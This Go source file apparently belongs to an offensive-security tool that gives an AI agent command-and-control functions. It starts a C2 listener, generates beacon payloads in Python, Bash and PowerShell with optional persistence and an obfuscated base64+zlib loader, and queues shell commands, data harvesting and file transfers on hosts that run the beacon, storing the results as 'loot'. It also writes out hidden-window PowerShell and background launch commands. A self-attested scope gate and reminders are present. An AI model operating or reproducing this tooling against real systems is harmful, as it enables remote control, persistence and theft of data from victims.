package tools

import (
	"bytes"
	"compress/zlib"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"

	"github.com/redalert/redalert/internal/c2"
	"github.com/redalert/redalert/internal/events"
)

var (
	c2Mu       sync.Mutex
	c2Servers  = map[string]*c2.Server{}
	c2Callback = map[string]string{}
)

func c2Key(ctx *ToolContext) string {
	ws := ctx.Workspace
	if abs, err := filepath.Abs(ws); err == nil {
		ws = abs
	}
	if resolved, err := filepath.EvalSymlinks(ws); err == nil {
		ws = resolved
	}
	return ctx.SessionID + ":" + ws
}

func c2ServerFor(ctx *ToolContext) *c2.Server {
	c2Mu.Lock()
	defer c2Mu.Unlock()
	key := c2Key(ctx)
	if srv, ok := c2Servers[key]; ok {
		return srv
	}
	lootDir, err := ctx.Resolve("loot", true)
	if err != nil {
		lootDir = filepath.Join(ctx.Workspace, "loot")
	}
	srv := c2.NewServer(lootDir)
	c2Servers[key] = srv
	return srv
}

// GetC2Server returns a running C2 server for a session (for CLI/TUI status).
func GetC2Server(sessionID string) *c2.Server {
	c2Mu.Lock()
	defer c2Mu.Unlock()
	for key, srv := range c2Servers {
		if strings.HasPrefix(key, sessionID+":") && srv.Running() {
			return srv
		}
	}
	return nil
}

// StopAllC2 stops every running C2 server and clears registries.
func StopAllC2() {
	c2Mu.Lock()
	servers := make([]*c2.Server, 0, len(c2Servers))
	for _, srv := range c2Servers {
		servers = append(servers, srv)
	}
	c2Servers = map[string]*c2.Server{}
	c2Callback = map[string]string{}
	c2Mu.Unlock()
	for _, srv := range servers {
		func() {
			defer func() { _ = recover() }()
			srv.Stop()
		}()
	}
}

func c2NotRunning() ToolResult {
	return ToolResult{
		OK:      false,
		Content: "C2 server is not running in this session. Call c2_start first (e.g. host='0.0.0.0', port=8443, callback_url='http://YOUR_IP:8443').",
		Summary: "c2 not running",
		Data:    map[string]any{},
	}
}

func c2ScopeGate(ctx *ToolContext) *ToolResult {
	if ctx.Scope == nil || len(ctx.Scope.Entries) == 0 {
		return &ToolResult{
			OK: false,
			Content: "SCOPE ERROR: no authorized scope is configured. C2 payloads may only be deployed against " +
				"explicitly authorized targets — set the scope first (TUI: F3, CLI: --scope ... --authorized).",
			Summary: "scope not set",
			Data:    map[string]any{},
		}
	}
	if !ctx.Scope.Authorized {
		return &ToolResult{
			OK: false,
			Content: "SCOPE ERROR: the scope has not been authorized. Confirm you are authorized to control these " +
				"targets (TUI: F3, CLI: --authorized) before starting C2 or generating payloads.",
			Summary: "scope not authorized",
			Data:    map[string]any{},
		}
	}
	return nil
}

func mapString(m map[string]any, key, def string) string {
	if m == nil {
		return def
	}
	v, ok := m[key]
	if !ok || v == nil {
		return def
	}
	if s, ok := v.(string); ok {
		if s == "" {
			return def
		}
		return s
	}
	return fmt.Sprint(v)
}

func mapInt(m map[string]any, key string) int {
	if m == nil {
		return 0
	}
	v, ok := m[key]
	if !ok || v == nil {
		return 0
	}
	switch x := v.(type) {
	case int:
		return x
	case int64:
		return int(x)
	case float64:
		return int(x)
	case json.Number:
		n, _ := x.Int64()
		return int(n)
	}
	return 0
}

func pyReprValue(v any) string {
	switch x := v.(type) {
	case nil:
		return "None"
	case bool:
		return pyBool(x)
	case string:
		return pyRepr(x)
	case int:
		return fmt.Sprint(x)
	case int64:
		return fmt.Sprint(x)
	case float64:
		return formatPyFloat(x)
	case json.Number:
		return x.String()
	case []string:
		parts := make([]string, len(x))
		for i, s := range x {
			parts[i] = pyRepr(s)
		}
		return "[" + strings.Join(parts, ", ") + "]"
	case []any:
		parts := make([]string, len(x))
		for i, it := range x {
			parts[i] = pyReprValue(it)
		}
		return "[" + strings.Join(parts, ", ") + "]"
	case map[string]any:
		keys := make([]string, 0, len(x))
		for k := range x {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		parts := make([]string, 0, len(keys))
		for _, k := range keys {
			parts = append(parts, pyRepr(k)+": "+pyReprValue(x[k]))
		}
		return "{" + strings.Join(parts, ", ") + "}"
	}
	return pyRepr(fmt.Sprint(v))
}

func commaInt(n int64) string {
	s := fmt.Sprint(n)
	neg := strings.HasPrefix(s, "-")
	if neg {
		s = s[1:]
	}
	var b strings.Builder
	for i, r := range s {
		if i > 0 && (len(s)-i)%3 == 0 {
			b.WriteByte(',')
		}
		b.WriteRune(r)
	}
	if neg {
		return "-" + b.String()
	}
	return b.String()
}

func c2StartSpec() *ToolSpec {
	return NewSpec(
		"c2_start",
		"Start the session's built-in HTTP command-and-control listener (background thread) and create a loot directory for results/uploaded files. Use only on authorized engagements. Bind 127.0.0.1 for local labs or 0.0.0.0 with a callback_url reachable from the target network. Returns the operator token; keep it secret from the target.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			if gate := c2ScopeGate(ctx); gate != nil {
				return *gate, nil
			}
			host := argString(args, "host", "127.0.0.1")
			port := argInt(args, "port", 8443)
			token, _ := argStringPresent(args, "token")
			callbackURL, _ := argStringPresent(args, "callback_url")
			server := c2ServerFor(ctx)
			var info map[string]any
			if server.Running() {
				info = server.Info()
			} else {
				var err error
				info, err = server.Start(host, port, token, "")
				if err != nil {
					return ToolResult{OK: false, Content: fmt.Sprintf("Could not bind C2 server on %s:%d: %s. Try another port.", host, port, err.Error()), Data: map[string]any{}}, nil
				}
			}
			key := c2Key(ctx)
			c2Mu.Lock()
			if callbackURL != "" {
				c2Callback[key] = strings.TrimRight(callbackURL, "/")
			}
			callback := c2Callback[key]
			c2Mu.Unlock()
			if callback == "" {
				callback = mapString(info, "url", "")
			}
			if ctx.Emit != nil {
				ctx.Emit(events.New("status", "", map[string]any{"state": "running", "detail": "C2 listening on " + mapString(info, "bind_url", "")}))
			}
			callbackNote := ""
			if callbackURL == "" {
				callbackNote = "  (pass callback_url to c2_start if the target reaches you on another IP)"
			}
			lines := []string{
				"C2 server running.",
				"  bind:         " + mapString(info, "bind_url", ""),
				"  callback URL: " + callback + callbackNote,
				"  operator token: " + mapString(info, "token", ""),
				"  loot dir:     " + mapString(info, "loot_dir", ""),
				"",
				"Next: c2_generate_payload(os='python'|'bash'|'powershell') to write a beacon, deliver it to the authorized target, " +
					"then use c2_status / c2_task / c2_collect / c2_results / c2_loot.",
			}
			data := map[string]any{}
			for k, v := range info {
				data[k] = v
			}
			data["callback_url"] = callback
			r := NewResult(strings.Join(lines, "\n"))
			r.Data = data
			return r, nil
		},
		Prop{Name: "host", Default: "127.0.0.1", Desc: "Bind address (127.0.0.1 or 0.0.0.0)"},
		Prop{Name: "port", Type: "integer", Default: 8443, Desc: "Bind port (0 picks a free port)"},
		Prop{Name: "token", Desc: "Optional operator/enrollment token (generated when omitted)"},
		Prop{Name: "callback_url", Desc: "URL the target beacon should call, e.g. http://10.10.14.5:8443"},
	)
}

func c2GeneratePayloadSpec() *ToolSpec {
	return NewSpec(
		"c2_generate_payload",
		"Generate a standalone C2 beacon/payload script (Python, Bash or PowerShell) configured for this session's server. The payload registers, polls for tasks (shell/collect/download/upload/ping) and returns results; optional persistence adds a Run key / crontab / autostart entry. Writes the file into the workspace (payloads/). Supports optional base64+zlib loader wrapper for Python. Does not deliver or execute the payload itself.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			if gate := c2ScopeGate(ctx); gate != nil {
				return *gate, nil
			}
			osName := argString(args, "os", "python")
			output, _ := argStringPresent(args, "output")
			interval := argFloat(args, "interval", 5.0)
			jitter := argFloat(args, "jitter", 0.25)
			persist := argBool(args, "persist", false)
			wrapLoader := argBool(args, "wrap_loader", false)
			callbackURL, _ := argStringPresent(args, "callback_url")
			server := c2ServerFor(ctx)
			if !server.Running() {
				return c2NotRunning(), nil
			}
			kind := strings.ToLower(strings.TrimSpace(osName))
			type tmplDef struct {
				text string
				ext  string
				name string
			}
			pyDef := tmplDef{c2.PyBeacon, "py", "beacon.py"}
			shDef := tmplDef{c2.SHBeacon, "sh", "beacon.sh"}
			psDef := tmplDef{c2.PSBeacon, "ps1", "beacon.ps1"}
			templates := map[string]tmplDef{"python": pyDef, "bash": shDef, "powershell": psDef, "ps1": psDef, "sh": shDef}
			def, ok := templates[kind]
			if !ok {
				return ToolResult{OK: false, Content: fmt.Sprintf("Unsupported payload OS %s; choose python, bash or powershell.", pyRepr(osName)), Data: map[string]any{}}, nil
			}
			key := c2Key(ctx)
			c2Mu.Lock()
			cb := c2Callback[key]
			c2Mu.Unlock()
			url := strings.TrimRight(callbackURL, "/")
			if url == "" {
				url = strings.TrimRight(cb, "/")
			}
			if url == "" {
				url = strings.TrimRight(mapString(server.Info(), "url", ""), "/")
			}
			if interval < 1.0 {
				interval = 1.0
			}
			if interval > 3600.0 {
				interval = 3600.0
			}
			if jitter < 0.0 {
				jitter = 0.0
			}
			if jitter > 2.0 {
				jitter = 2.0
			}
			code := c2.Render(def.text, url, server.Token(), interval, jitter, persist)
			rel := output
			if rel == "" {
				rel = "payloads/" + def.name
			}
			if strings.HasSuffix(rel, "/") || strings.HasSuffix(rel, "\\") {
				rel = rel + def.name
			}
			dest, err := ctx.Resolve(rel, true)
			if err != nil {
				return ToolResult{}, err
			}
			if err := os.MkdirAll(filepath.Dir(dest), 0o755); err != nil {
				return ToolResult{}, pyErr("OSError", "%s", err.Error())
			}
			if err := os.WriteFile(dest, []byte(code), 0o644); err != nil {
				return ToolResult{}, pyErr("OSError", "%s", err.Error())
			}
			extra := []string{}
			loaderPath := ""
			if wrapLoader {
				if kind != "python" {
					extra = append(extra, "wrap_loader is only supported for python payloads (ignored).")
				} else {
					var zbuf bytes.Buffer
					zw := zlib.NewWriter(&zbuf)
					_, _ = zw.Write([]byte(code))
					_ = zw.Close()
					b64 := base64.StdEncoding.EncodeToString(zbuf.Bytes())
					loader := "import base64,zlib\n" +
						"exec(compile(zlib.decompress(base64.b64decode('" + b64 + "')).decode(),'<beacon>','exec'))\n"
					base := filepath.Base(dest)
					stem := strings.TrimSuffix(base, filepath.Ext(base))
					loaderDest := filepath.Join(filepath.Dir(dest), stem+"_loader.py")
					if werr := os.WriteFile(loaderDest, []byte(loader), 0o644); werr != nil {
						return ToolResult{}, pyErr("OSError", "%s", werr.Error())
					}
					loaderPath = loaderDest
					extra = append(extra, "Encoded loader written to "+loaderDest)
				}
			}
			name := filepath.Base(dest)
			lines := []string{
				fmt.Sprintf("Generated %s C2 beacon: %s", kind, dest),
				"  callback URL: " + url,
				fmt.Sprintf("  poll interval: %ss  jitter: %s", formatPyFloat(interval), formatPyFloat(jitter)),
				"  persist: " + pyBool(persist),
				"",
				"Run on the authorized target (examples):",
				"  python3 beacon.py            (remove the .py extension dependencies: none, stdlib only)",
				"  nohup bash beacon.sh >/dev/null 2>&1 &",
				"  powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File beacon.ps1",
				"For Windows .exe packaging (optional, on your own build host): pyinstaller --onefile --noconsole " + name,
				"Then watch for the agent with c2_status.",
			}
			if len(extra) > 0 {
				lines = append(lines, "")
				lines = append(lines, extra...)
			}
			if persist {
				lines = append(lines, "Persistence was requested: the payload installs a Run key / crontab / autostart entry at runtime.")
			}
			lines = append(lines, "", "Reminder: deploy only to hosts within the authorized scope. Delete loaders/persistence when the engagement ends.")
			if ctx.Emit != nil {
				ctx.Emit(events.New("status", "", map[string]any{"state": "running", "detail": "payload generated: " + name}))
			}
			r := NewResult(strings.Join(lines, "\n"))
			r.Data = map[string]any{"path": dest, "loader": loaderPath, "url": url, "os": kind}
			return r, nil
		},
		Prop{Name: "os", Enum: []string{"python", "bash", "powershell"}, Default: "python"},
		Prop{Name: "output", Desc: "Output path inside the workspace (default payloads/beacon_<os>.<ext>)"},
		Prop{Name: "interval", Type: "number", Default: 5.0, Desc: "Beacon poll interval in seconds"},
		Prop{Name: "jitter", Type: "number", Default: 0.25, Desc: "Random jitter fraction 0-1"},
		Prop{Name: "persist", Type: "boolean", Default: false, Desc: "Add persistence (Run key/crontab/autostart)"},
		Prop{Name: "wrap_loader", Type: "boolean", Default: false, Desc: "Python only: emit an additional base64+zlib encoded loader script"},
		Prop{Name: "callback_url", Desc: "Override callback URL (default from c2_start)"},
	)
}

func c2StatusSpec() *ToolSpec {
	return NewSpec(
		"c2_status",
		"Show the C2 server status: connected agents (online/offline, host, user, OS, pending tasks) and task counts.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			agentFilter, _ := argStringPresent(args, "agent_id")
			server := c2ServerFor(ctx)
			if !server.Running() {
				return NewResult("C2 server is not running in this session."), nil
			}
			status := server.Status()
			lines := []string{
				fmt.Sprintf("C2 server %s · uptime since %s", mapString(status, "bind_url", ""), mapString(status, "started_at", "")),
				"loot dir: " + mapString(status, "loot_dir", ""),
				fmt.Sprintf("agents: %d · tasks: %s", mapInt(status, "agent_count"), pyReprValue(status["task_counts"])),
			}
			agents, _ := status["agents"].([]map[string]any)
			if len(agents) == 0 {
				lines = append(lines, "No agents have checked in yet. Deliver a generated payload to an authorized target and wait for its interval.")
			}
			for _, agent := range agents {
				state := "offline"
				if on, ok := agent["online"].(bool); ok && on {
					state = "ONLINE"
				}
				lines = append(lines, fmt.Sprintf("- %s [%s] %s \\ %s · %s · pid %d · remote %s · seen %s · pending %d / delivered %d / done %d",
					mapString(agent, "id", ""), state, mapString(agent, "hostname", "?"), mapString(agent, "username", "?"),
					mapString(agent, "os", "?"), mapInt(agent, "pid"), mapString(agent, "remote_addr", "?"),
					mapString(agent, "last_seen", ""), mapInt(agent, "pending_tasks"), mapInt(agent, "delivered_tasks"), mapInt(agent, "done_tasks")))
			}
			tasks := server.Tasks(agentFilter)
			if len(tasks) > 0 {
				lines = append(lines, "Recent tasks:")
				shown := tasks
				if len(shown) > 15 {
					shown = shown[len(shown)-15:]
				}
				for _, task := range shown {
					lines = append(lines, fmt.Sprintf("  #%d [%s] %s %s %s", mapInt(task, "id"), mapString(task, "status", ""),
						mapString(task, "agent_id", ""), mapString(task, "kind", ""), firstRunes(pyReprValue(task["payload"]), 120)))
				}
			}
			r := NewResult(strings.Join(lines, "\n"))
			r.Data = status
			return r, nil
		},
		Prop{Name: "agent_id", Desc: "Optional agent id to filter tasks for"},
	)
}

func c2TaskSpec() *ToolSpec {
	return NewSpec(
		"c2_task",
		"Queue a task for a connected agent and optionally wait for the result. Kinds: shell (run a command), collect (harvest system/network/users/processes/files/installed data into loot), download (pull a file back as base64, saved to loot), upload (drop a file from operator to target; provide content_b64), ping. Returns task id and, when wait_seconds > 0, the result.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			agentID := argString(args, "agent_id", "")
			kind := argString(args, "kind", "shell")
			command, _ := argStringPresent(args, "command")
			remotePath, _ := argStringPresent(args, "remote_path")
			contentB64, _ := argStringPresent(args, "content_b64")
			timeout := argInt(args, "timeout", 60)
			waitSeconds := argInt(args, "wait_seconds", 0)
			server := c2ServerFor(ctx)
			if !server.Running() {
				return c2NotRunning(), nil
			}
			kind = strings.ToLower(strings.TrimSpace(kind))
			validKind := false
			for _, k := range c2.TaskKinds {
				if k == kind {
					validKind = true
					break
				}
			}
			if !validKind {
				return ToolResult{OK: false, Content: fmt.Sprintf("Unsupported kind %s; use one of %s", pyRepr(kind), strings.Join(c2.TaskKinds, ", ")), Data: map[string]any{}}, nil
			}
			payload := map[string]any{}
			switch kind {
			case "shell":
				if command == "" {
					return ToolResult{OK: false, Content: "kind=shell requires command.", Data: map[string]any{}}, nil
				}
				payload = map[string]any{"command": command, "timeout": timeout}
			case "collect":
				payload = map[string]any{"kind": "all"}
				if paths := argStringSlice(args, "paths"); len(paths) > 0 {
					payload["paths"] = paths
				}
			case "download":
				if remotePath == "" {
					return ToolResult{OK: false, Content: "kind=download requires remote_path.", Data: map[string]any{}}, nil
				}
				payload = map[string]any{"remote_path": remotePath}
			case "upload":
				if remotePath == "" || contentB64 == "" {
					return ToolResult{OK: false, Content: "kind=upload requires remote_path and content_b64.", Data: map[string]any{}}, nil
				}
				payload = map[string]any{"remote_path": remotePath, "content_b64": contentB64}
			}
			task, err := server.QueueTask(agentID, kind, payload)
			if err != nil {
				var ke *c2.C2KeyError
				if asKeyError(err, &ke) {
					return ToolResult{OK: false, Content: err.Error() + ". Call c2_status to list connected agents.", Data: map[string]any{}}, nil
				}
				return ToolResult{OK: false, Content: err.Error(), Data: map[string]any{}}, nil
			}
			lines := []string{fmt.Sprintf("Queued task #%d (%s) for agent %s; status=%s.", mapInt(task, "id"), kind, agentID, mapString(task, "status", ""))}
			if waitSeconds > 0 {
				final := server.WaitForResult(mapInt(task, "id"), float64(waitSeconds))
				if final != nil {
					task = final
				}
				lines = formatC2Task(task, true)
				status := mapString(task, "status", "")
				if status == "pending" || status == "delivered" {
					lines = append(lines, fmt.Sprintf("(still %s after %ds — use c2_wait or c2_results later)", status, waitSeconds))
				}
			}
			r := NewResult(strings.Join(lines, "\n"))
			r.Data = map[string]any{"task": task}
			return r, nil
		},
		Prop{Name: "agent_id", Desc: "Target agent id from c2_status", Required: true},
		Prop{Name: "kind", Enum: c2.TaskKinds, Default: "shell"},
		Prop{Name: "command", Desc: "Shell command for kind=shell"},
		Prop{Name: "remote_path", Desc: "Target file path for download/upload"},
		Prop{Name: "paths", Type: "array", Desc: "Paths to enumerate/read for kind=collect (optional)", Raw: map[string]any{"items": map[string]any{"type": "string"}}},
		Prop{Name: "content_b64", Desc: "Base64 content for kind=upload (operator -> target)"},
		Prop{Name: "timeout", Type: "integer", Default: 60, Desc: "Command timeout on the agent (seconds)"},
		Prop{Name: "wait_seconds", Type: "integer", Default: 0, Desc: "Wait up to N seconds for completion (0 = do not wait)"},
	)
}

func argStringSlice(args map[string]any, key string) []string {
	v, ok := args[key]
	if !ok || v == nil {
		return nil
	}
	out := []string{}
	switch x := v.(type) {
	case []any:
		for _, it := range x {
			out = append(out, fmt.Sprint(it))
		}
	case []string:
		out = append(out, x...)
	case string:
		if x != "" {
			out = append(out, x)
		}
	}
	return out
}

func asKeyError(err error, target **c2.C2KeyError) bool {
	if ke, ok := err.(*c2.C2KeyError); ok {
		*target = ke
		return true
	}
	return false
}

func c2WaitSpec() *ToolSpec {
	return NewSpec(
		"c2_wait",
		"Wait for a queued C2 task to finish and return its output (polls in a background thread, up to timeout seconds).",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			taskID := argInt(args, "task_id", 0)
			timeout := argInt(args, "timeout", 30)
			server := c2ServerFor(ctx)
			if !server.Running() {
				return c2NotRunning(), nil
			}
			wait := timeout
			if wait < 1 {
				wait = 1
			}
			task := server.WaitForResult(taskID, float64(wait))
			if task == nil {
				return ToolResult{OK: false, Content: fmt.Sprintf("Task #%d not found.", taskID), Data: map[string]any{}}, nil
			}
			text := strings.Join(formatC2Task(task, true), "\n")
			status := mapString(task, "status", "")
			if status == "pending" || status == "delivered" {
				text += fmt.Sprintf("\n(still %s after %ds)", status, timeout)
			}
			r := NewResult(text)
			r.Data = map[string]any{"task": task}
			return r, nil
		},
		Prop{Name: "task_id", Type: "integer", Required: true},
		Prop{Name: "timeout", Type: "integer", Default: 30, Desc: "Maximum seconds to wait"},
	)
}

func c2ResultsSpec() *ToolSpec {
	return NewSpec(
		"c2_results",
		"Retrieve completed task results from connected agents (newest last). Use since_id to fetch only newer tasks and include_output=false for a compact status view.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			agentID, _ := argStringPresent(args, "agent_id")
			sinceID := argInt(args, "since_id", 0)
			limit := argInt(args, "limit", 10)
			includeOutput := argBool(args, "include_output", true)
			server := c2ServerFor(ctx)
			if !server.Running() {
				return c2NotRunning(), nil
			}
			results := server.Results(agentID, sinceID)
			shown := results
			if includeOutput {
				n := limit
				if n < 1 {
					n = 1
				}
				if len(results) > n {
					shown = results[len(results)-n:]
				}
			}
			if len(shown) == 0 {
				return NewResult(fmt.Sprintf("No completed results yet (since_id=%d). Pending tasks: %d.", sinceID, len(server.Tasks(agentID)))), nil
			}
			blocks := []string{}
			for _, task := range shown {
				blocks = append(blocks, strings.Join(formatC2Task(task, includeOutput), "\n"))
				blocks = append(blocks, "")
			}
			lastID := sinceID
			if len(results) > 0 {
				lastID = mapInt(results[len(results)-1], "id")
			}
			r := NewResult(strings.TrimSpace(strings.Join(blocks, "\n")))
			r.Data = map[string]any{"results": results, "last_id": lastID}
			return r, nil
		},
		Prop{Name: "agent_id", Desc: "Optional agent filter"},
		Prop{Name: "since_id", Type: "integer", Default: 0, Desc: "Only return tasks with id > since_id"},
		Prop{Name: "limit", Type: "integer", Default: 10, Desc: "Max results to show (newest kept)"},
		Prop{Name: "include_output", Type: "boolean", Default: true},
	)
}

func c2CollectSpec() *ToolSpec {
	return NewSpec(
		"c2_collect",
		"Harvest data from a connected agent into the loot directory. Convenience wrapper around a collect task: gathers system info, environment, network config/listeners, processes, users, directory listings/file reads (paths) and installed software. Optionally waits for completion.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			agentID := argString(args, "agent_id", "")
			paths := argStringSlice(args, "paths")
			kind := argString(args, "kind", "all")
			waitSeconds := argInt(args, "wait_seconds", 0)
			server := c2ServerFor(ctx)
			if !server.Running() {
				return c2NotRunning(), nil
			}
			payload := map[string]any{"kind": kind}
			if len(paths) > 0 {
				payload["paths"] = paths
			}
			task, err := server.QueueTask(agentID, "collect", payload)
			if err != nil {
				var ke *c2.C2KeyError
				if asKeyError(err, &ke) {
					return ToolResult{OK: false, Content: err.Error() + ". Call c2_status to list connected agents.", Data: map[string]any{}}, nil
				}
				return ToolResult{OK: false, Content: err.Error(), Data: map[string]any{}}, nil
			}
			text := fmt.Sprintf("Queued collect task #%d (kind=%s) for agent %s.", mapInt(task, "id"), kind, agentID)
			if waitSeconds > 0 {
				final := server.WaitForResult(mapInt(task, "id"), float64(waitSeconds))
				if final != nil {
					task = final
				}
				text = strings.Join(formatC2Task(task, true), "\n")
				status := mapString(task, "status", "")
				if status == "pending" || status == "delivered" {
					text += fmt.Sprintf("\n(still %s after %ds — use c2_wait or c2_results later)", status, waitSeconds)
				}
			}
			r := NewResult(text)
			r.Data = map[string]any{"task": task}
			return r, nil
		},
		Prop{Name: "agent_id", Required: true},
		Prop{Name: "paths", Type: "array", Desc: "Extra files/directories to read/list on the target", Raw: map[string]any{"items": map[string]any{"type": "string"}}},
		Prop{Name: "kind", Enum: []string{"all", "system", "env", "network", "processes", "users", "files", "installed"}, Default: "all"},
		Prop{Name: "wait_seconds", Type: "integer", Default: 0},
	)
}

func c2LootSpec() *ToolSpec {
	return NewSpec(
		"c2_loot",
		"Inspect loot saved by the C2 server (task collect/download outputs and uploaded files). action='list' shows files in the loot dir; action='read' returns one file (name from list, max 20000 chars).",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			action := argString(args, "action", "list")
			name, _ := argStringPresent(args, "name")
			maxChars := argInt(args, "max_chars", 20000)
			lootDir, err := ctx.Resolve("loot", true)
			if err != nil {
				return ToolResult{}, err
			}
			st, serr := os.Stat(lootDir)
			if serr != nil || !st.IsDir() {
				return NewResult("No loot directory yet — nothing has been collected."), nil
			}
			entries, _ := os.ReadDir(lootDir)
			files := []string{}
			for _, e := range entries {
				if !e.IsDir() {
					files = append(files, e.Name())
				}
			}
			sort.Strings(files)
			if action == "list" {
				if len(files) == 0 {
					return NewResult("Loot directory is empty: " + lootDir), nil
				}
				lines := []string{fmt.Sprintf("Loot (%d files) in %s:", len(files), lootDir)}
				for _, f := range files {
					info, ierr := os.Stat(filepath.Join(lootDir, f))
					size := int64(0)
					if ierr == nil {
						size = info.Size()
					}
					lines = append(lines, fmt.Sprintf("  %s  (%s bytes)", f, commaInt(size)))
				}
				lines = append(lines, "Use c2_loot(action='read', name='<file>') to view one.")
				r := NewResult(strings.Join(lines, "\n"))
				r.Data = map[string]any{"files": files}
				return r, nil
			}
			if action == "read" {
				if name == "" {
					return ToolResult{OK: false, Content: "action='read' requires name (from action='list').", Data: map[string]any{}}, nil
				}
				target := filepath.Join(lootDir, filepath.Base(strings.ReplaceAll(name, "\\", "/")))
				if resolved, rerr := filepath.EvalSymlinks(target); rerr == nil {
					target = resolved
				}
				lootResolved := lootDir
				if resolved, rerr := filepath.EvalSymlinks(lootDir); rerr == nil {
					lootResolved = resolved
				}
				tst, terr := os.Stat(target)
				if filepath.Dir(target) != lootResolved || terr != nil || tst.IsDir() {
					return ToolResult{OK: false, Content: fmt.Sprintf("Loot file %s not found.", pyRepr(name)), Data: map[string]any{}}, nil
				}
				raw, rerr := os.ReadFile(target)
				if rerr != nil {
					return ToolResult{OK: false, Content: fmt.Sprintf("Loot file %s not found.", pyRepr(name)), Data: map[string]any{}}, nil
				}
				limit := maxChars
				if limit < 500 {
					limit = 500
				}
				chunk := raw
				if len(chunk) > limit {
					chunk = chunk[:limit]
				}
				text := decodeUTF8Lossy(chunk)
				note := ""
				if len(raw) > limit {
					note = fmt.Sprintf("\n... [truncated; %s bytes total]", commaInt(int64(len(raw))))
				}
				return NewResult(fmt.Sprintf("%s:\n\n%s%s", filepath.Base(target), text, note)), nil
			}
			return ToolResult{OK: false, Content: "action must be 'list' or 'read'.", Data: map[string]any{}}, nil
		},
		Prop{Name: "action", Enum: []string{"list", "read"}, Default: "list"},
		Prop{Name: "name", Desc: "Loot filename for action=read"},
		Prop{Name: "max_chars", Type: "integer", Default: 20000},
	)
}

func c2StopSpec() *ToolSpec {
	return NewSpec(
		"c2_stop",
		"Stop the session's C2 listener and release its port. Collected loot files remain in the workspace.",
		"active",
		func(ctx *ToolContext, args map[string]any) (ToolResult, error) {
			server := c2ServerFor(ctx)
			if !server.Running() {
				return NewResult("C2 server is already stopped."), nil
			}
			info := server.Info()
			server.Stop()
			loot, err := ctx.Resolve("loot", false)
			if err != nil {
				loot = filepath.Join(ctx.Workspace, "loot")
			}
			if resolved, rerr := filepath.EvalSymlinks(loot); rerr == nil {
				loot = resolved
			}
			return NewResult(fmt.Sprintf("Stopped C2 listener on %s. Loot preserved at %s.", mapString(info, "bind_url", ""), loot)), nil
		},
	)
}

func formatC2Task(task map[string]any, full bool) []string {
	exit := "None"
	if v, ok := task["exit_code"]; ok && v != nil {
		exit = fmt.Sprint(v)
	}
	completed := "None"
	if v, ok := task["completed_at"]; ok && v != nil {
		completed = fmt.Sprint(v)
	}
	lines := []string{
		fmt.Sprintf("Task #%d [%s] agent=%s kind=%s exit=%s", mapInt(task, "id"), mapString(task, "status", ""), mapString(task, "agent_id", ""), mapString(task, "kind", ""), exit),
		fmt.Sprintf("  created: %s  completed: %s", mapString(task, "created_at", "None"), completed),
	}
	if lf := mapString(task, "loot_file", ""); lf != "" {
		lines = append(lines, "  loot: "+lf)
	}
	if full {
		output := ""
		if v, ok := task["output"]; ok && v != nil {
			output = fmt.Sprint(v)
		}
		runes := []rune(output)
		if len(runes) > 9000 {
			output = string(runes[:9000]) + fmt.Sprintf("\n... [truncated; %d chars total]", len(runes))
		}
		lines = append(lines, "  output:")
		body := output
		if body == "" {
			body = "(empty)"
		}
		for _, line := range splitLines(body) {
			lines = append(lines, "    "+line)
		}
	}
	return lines
}

func c2Specs() []*ToolSpec {
	return []*ToolSpec{c2StartSpec(), c2GeneratePayloadSpec(), c2StatusSpec(), c2TaskSpec(), c2WaitSpec(), c2ResultsSpec(), c2CollectSpec(), c2LootSpec(), c2StopSpec()}
}
